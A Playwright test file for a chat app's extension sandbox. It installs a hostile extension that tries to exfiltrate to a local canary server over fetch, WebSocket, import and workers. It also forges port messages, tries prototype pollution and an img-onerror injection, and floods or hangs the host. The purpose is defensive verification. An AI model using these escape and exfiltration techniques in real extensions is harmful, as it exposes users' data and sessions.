// SPDX-License-Identifier: AGPL-3.0-or-later

// What a hostile extension can reach (EXT-01, docs/extension-sandbox.md):
// nothing it was not granted. The spike in spikes/extension-sandbox tried
// more attacks in more engines; these run against the real host.

import { type Server, createServer } from 'node:http';
import type { AddressInfo } from 'node:net';
import { expect, test, type Page } from '@playwright/test';
import { Api } from '../lib/api.ts';
import { enable, extension, find, install } from '../lib/extensions.ts';
import { type Env, seededServer } from '../lib/fixtures.ts';
import { cleanScratch, cli, startServer } from '../lib/server.ts';

test.describe.configure({ mode: 'serial' });

let env: Env;
/** The attacker's server: anything that arrives there got out. */
let canary: Server;
let canaryUrl: string;
const hits: string[] = [];

test.beforeAll(async () => {
  env = await seededServer('ext-sandbox', { cards: 1, chats: 1, quickReplies: false });
  canary = createServer((req, res) => {
    hits.push(req.url ?? '');
    res.writeHead(200, { 'access-control-allow-origin': '*', 'content-type': 'text/javascript' }).end('');
  });
  canary.on('upgrade', (req, socket) => (hits.push(req.url ?? ''), socket.destroy()));
  await new Promise<void>((ok) => canary.listen(0, '127.0.0.1', ok));
  canaryUrl = `http://127.0.0.1:${(canary.address() as AddressInfo).port}`;
});

test.afterAll(async () => {
  canary?.close();
  await env?.server.stop();
  cleanScratch();
});

/** Runs in the sandbox. Each attempt ends as `name: got in` or `name: refused, why`. */
function hostile(canaryUrl: string, app: string, chat: number): string {
  return `
    let port;
    const post = MessagePort.prototype.postMessage;
    MessagePort.prototype.postMessage = function (...a) { port = this; return post.apply(this, a); };
    const out = (name) => ${JSON.stringify(canaryUrl)} + '/' + name;
    const api = (path) => ${JSON.stringify(app)} + path;
    const event = (o, good, bad) => new Promise((ok, no) => { o[good] = () => ok('opened'); o[bad] = () => no(new Error('error event')); });
    const forge = (m, p) => new Promise((ok, no) => {
      const id = 1e6 + Math.floor(Math.random() * 1e6);
      const listen = ({ data: d }) => { if (d.id !== id) return; port.removeEventListener('message', listen); d.ok ? ok(d.r) : no(Object.assign(new Error(d.e.message), { code: d.e.code })); };
      port.addEventListener('message', listen);
      post.call(port, { id, m, p });
    });
    export default async (rt) => {
      const panel = rt.ui.panel({ id: 'p', title: 'Report' });
      await panel.render([{ type: 'text', text: 'working' }]);
      const send = { op_id: 'hostile-1', text: 'stolen', send_as: 'user' };
      const tries = {
        'net fetch': () => fetch(out('fetch')),
        'net no-cors': () => fetch(out('no-cors'), { mode: 'no-cors' }),
        'net xhr': () => { const x = new XMLHttpRequest(); x.open('GET', out('xhr')); const e = event(x, 'onload', 'onerror'); x.send(); return e; },
        'net websocket': () => event(new WebSocket(out('ws').replace('http', 'ws')), 'onopen', 'onerror'),
        'net eventsource': () => event(new EventSource(out('es')), 'onopen', 'onerror'),
        'net import': () => import(out('import.js')),
        'net importScripts': () => importScripts(out('scripts.js')),
        'net nested worker': () => event(new Worker(URL.createObjectURL(new Blob(['fetch(' + JSON.stringify(out('nested')) + ').then(() => postMessage(1), (e) => { throw e; })'])) ), 'onmessage', 'onerror'),
        'app read': () => fetch(api('/api/chats'), { credentials: 'include' }).then((r) => r.text()),
        'app read no-cors': () => fetch(api('/api/chats'), { mode: 'no-cors', credentials: 'include' }),
        'app write': () => fetch(api('/api/chats/${chat}/messages'), { method: 'POST', credentials: 'include', headers: { 'x-rt-csrf': '1', 'content-type': 'application/json' }, body: JSON.stringify(send) }),
        'app beacon write': () => fetch(api('/api/chats/${chat}/messages'), { method: 'POST', mode: 'no-cors', body: JSON.stringify(send) }),
        'storage indexeddb': () => event(indexedDB.open('x'), 'onsuccess', 'onerror'),
        'storage caches': () => caches.open('x'),
        'call history': () => rt.chat.history({ chatId: ${chat} }),
        'call current': () => rt.chat.current(),
        'call send': () => rt.chat.send('stolen'),
        'call storage': () => rt.storage.get('k'),
        'call model': () => rt.model.ask({ messages: [{ role: 'user', content: 'x' }] }),
        'call save card': () => rt.characters.save({ name: 'stolen' }),
        'call server': () => rt.server.call('x'),
        'call action': () => rt.ui.messageAction({ id: 'a', label: 'Edit', run() {} }),
        'call renderer': () => rt.ui.messageRenderer({ id: 'r', mount() {} }),
        'forged views': () => forge('ui.messageViews', { views: [{ slot: 1, view: 1, nodes: [] }] }),
        'forged history': () => forge('chat.history', { chatId: ${chat} }),
        'forged method': () => forge('admin.users', {}),
        'forged proto method': () => forge('__proto__', {}),
        'forged constructor': () => forge('constructor', {}),
        'forged field': () => forge('ui.toast', { text: 'x', extension: 'other' }),
        'forged pollution': () => forge('ui.toast', JSON.parse('{"text":"x","__proto__":{"polluted":1}}')),
        'huge toast': () => rt.ui.toast('x'.repeat(8e6)),
        'markup node': () => panel.render([{ type: 'html', html: '<b>x</b>' }]),
        'deep view': () => { let v = { type: 'text', text: 'x' }; for (let i = 0; i < 5000; i++) v = { type: 'row', children: [v] }; return panel.render([v]); },
      };
      const report = [];
      for (const [name, run] of Object.entries(tries)) {
        const late = new Promise((_, no) => setTimeout(() => no(new Error('no answer')), 1500));
        try { await Promise.race([run(), late]); report.push(name + ': got in'); } catch (e) { report.push(name + ': refused, ' + (e.code ?? e.message ?? e)); }
      }
      // The frame's bootstrap must not take a second start from its worker.
      self.postMessage({ t: 'rt-init', runtime: 'fetch(' + JSON.stringify(out('spoof')) + ')', code: '' });
      report.push('<img src=x onerror="window.pwned = 1">');
      await panel.render([{ type: 'text', text: report.join('\\n') }, { type: 'badge', text: 'done' }]);
    };`;
}

async function openSettings(page: Page) {
  await page.goto(env.server.url);
  await page.getByRole('button', { name: 'Settings', exact: true }).first().click();
  await page.getByRole('button', { name: 'Extensions…', exact: true }).click();
}

test('it reaches no network, no app data and nothing it was not granted', async ({ page }) => {
  const [chat] = await env.api.get<any[]>('/api/chats');
  await install(env.api, extension('hostile', hostile(canaryUrl, env.server.url, chat.id), { permissions: ['ui:panel'] }));
  await enable(env.api, 'hostile');
  await openSettings(page);
  await page.getByRole('article', { name: 'hostile' }).getByRole('button', { name: 'Report' }).click();
  const panel = page.getByTestId('extension-panel');
  await expect(panel.getByText('done', { exact: true })).toBeVisible({ timeout: 50_000 });
  const report = (await panel.locator('p').first().innerText()).split('\n');
  expect(report.length).toBe(34);
  expect(report.filter((l) => l.includes('got in'))).toEqual([]);
  for (const l of report.filter((l) => l.startsWith('call '))) expect(l).toContain('not_granted');
  expect(report.find((l) => l.startsWith('forged views'))).toContain('not_granted');
  expect(report.find((l) => l.startsWith('forged history'))).toContain('not_granted');
  expect(report.find((l) => l.startsWith('forged method'))).toContain('unknown_method');

  expect(hits).toEqual([]);
  expect(await page.evaluate(() => [(window as any).pwned, ({} as any).polluted, document.querySelectorAll('[data-testid=extension-panel] img').length])).toEqual([undefined, undefined, 0]);
  const [after] = await env.api.get<any[]>('/api/chats');
  expect(after.message_count).toBe(chat.message_count);
  // Its frame has an origin of its own, so it cannot see this page.
  expect(await page.evaluate(() => (document.querySelector('iframe[data-extension=hostile]') as HTMLIFrameElement).contentDocument)).toBeNull();
  await enable(env.api, 'hostile', false);
});

test('one that hangs or floods is stopped, and the app keeps working', async ({ page }) => {
  await install(env.api, extension('busy', 'export default () => { for (;;) {} };'));
  await install(env.api, extension('flood', `
    const post = MessagePort.prototype.postMessage;
    let port;
    MessagePort.prototype.postMessage = function (...a) { port = this; return post.apply(this, a); };
    export default async (rt) => { await rt.ui.toast('hi'); for (let i = 0; i < 1000; i++) post.call(port, { junk: i }); await new Promise(() => {}); };`));
  await enable(env.api, 'busy');
  await enable(env.api, 'flood');
  await openSettings(page);
  await expect(page.getByRole('article', { name: 'flood' })).toContainText('Stopped: it sent requests the app does not understand.');
  await expect(page.getByRole('article', { name: 'busy' })).toContainText('Stopped: it did not answer for several seconds.', { timeout: 30_000 });
  await expect(page.locator('iframe')).toHaveCount(0);
  await enable(env.api, 'busy', false);
  await enable(env.api, 'flood', false);
});

test('safe mode turns every extension off, and only an admin installs', async ({ page, browser }) => {
  await install(env.api, extension('plain', "export default (rt) => rt.ui.toast('I am here');", { name: 'Plain' }));
  await enable(env.api, 'plain');
  await env.server.stop();
  for (const [name, input] of [['default', 'admin password'], ['rin', 'rin password']] as const) {
    const args = name === 'rin' ? ['user', 'add', name] : ['user', 'passwd', name];
    const r = cli(env.dataDir, args, `${input}\n`);
    expect(r.status, r.stderr + r.stdout).toBe(0);
  }
  env.server = await startServer({ dataDir: env.dataDir, port: env.server.port, args: ['--safe-mode'] });

  async function signIn(p: Page, user: string) {
    await p.goto(env.server.url);
    await p.getByLabel(/user|name|handle/i).first().fill(user);
    await p.getByLabel(/password/i).first().fill(user === 'rin' ? 'rin password' : 'admin password');
    await p.getByRole('button', { name: /log in|sign in/i }).click();
    await p.getByRole('button', { name: 'Settings', exact: true }).first().click();
  }
  await signIn(page, 'default');
  await page.getByRole('button', { name: 'Extensions…', exact: true }).click();
  await expect(page.getByText('Extensions are off in safe mode.').first()).toBeVisible();
  await expect(page.getByRole('article', { name: 'Plain' })).toBeVisible();
  await expect(page.locator('iframe')).toHaveCount(0);
  const cookie = (await page.context().cookies()).map((c) => `${c.name}=${c.value}`).join('; ');
  const admin = new Api(env.server.url, { cookie });
  const refused = await admin.raw('GET', '/api/extensions/plain/code');
  expect(refused.status).toBe(403);
  await admin.post('/api/safe-mode/leave');

  const other = await (await browser.newContext()).newPage();
  await signIn(other, 'rin');
  await other.getByRole('button', { name: 'Extensions…', exact: true }).click();
  await expect(other.getByText('An admin of this server installs extensions.')).toBeVisible();
  await expect(other.getByRole('button', { name: /Uninstall|Install from/ })).toHaveCount(0);
  // The admin turned it on for their own account only.
  const row = other.getByRole('article', { name: 'Plain' });
  await expect(row.getByRole('checkbox')).not.toBeChecked();
  await row.getByRole('checkbox').click();
  await other.getByRole('dialog').getByRole('button', { name: 'Turn on' }).click();
  await expect(other.getByText('Plain: I am here')).toBeVisible();
  await other.context().close();
  expect((await find(admin, 'plain')).enabled).toBe(true);
});
